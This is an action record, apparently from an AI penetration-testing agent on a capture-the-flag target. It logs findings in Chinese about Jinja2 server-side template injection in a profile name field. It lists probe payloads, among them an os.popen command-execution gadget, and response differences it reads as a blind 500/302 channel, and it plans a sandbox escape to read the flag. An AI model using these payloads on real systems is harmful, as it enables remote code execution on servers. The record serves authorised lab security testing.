# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## SSTI 反馈模型确认\n\n主体: POST /profile name 字段\n动作: 对比三类 payload 响应差异\n观测:\n- `{{7*7}}` → 302 + /home 回显原始字符串 `{{7*7}}`（未计算）\n- `{{self.__init__.__globals__}}` → 302（无500，说明对象访问语法合法但输出被吞）\n- `{{config.__class__.__init__.__globals__['os'].popen('sleep 3').read()}}` → 500 Internal Server Error\n控制含义:\n1. 模板引擎为 Jinja2（Werkzeug+Python 环境佐证），表达式在保存阶段被解析\n2. 简单表达式不触发渲染回显（存储型 SSTI + 渲染隔离）\n3. 复杂/危险表达式触发服务端异常（500 = 执行路径存在但被拦截或失败）\n4. 500 vs 302 构成可靠的布尔盲注通道：500=表达式被执行且出错，302=表达式未被执行或安全通过\n5. 下一步应使用纯计算型 Jinja2 payload（如 `{{7*'7'}}`、`{{''.__class__.__mro__}}`）区分\"语法错误\"与\"沙箱拦截\"，并尝试时间盲注变体（`{%if%}...{%endif%}` 包裹 sleep）绕过渲染限制","identifier":"ssti_feedback_model_confirmed","next_movements":[{"id":"analyze_500_error_signal","op":"done"},{"id":"identify_template_engine","op":"done"},{"content":"利用500/302差异构建布尔盲注通道，发送纯Jinja2计算探针确认执行语义","id":"confirm_blind_channel_via_500","op":"add"},{"content":"基于已确认的Jinja2引擎与500反馈通道，构造沙箱逃逸payload读取flag","id":"exploit_ssti_read_flag","op":"add"}]}
```

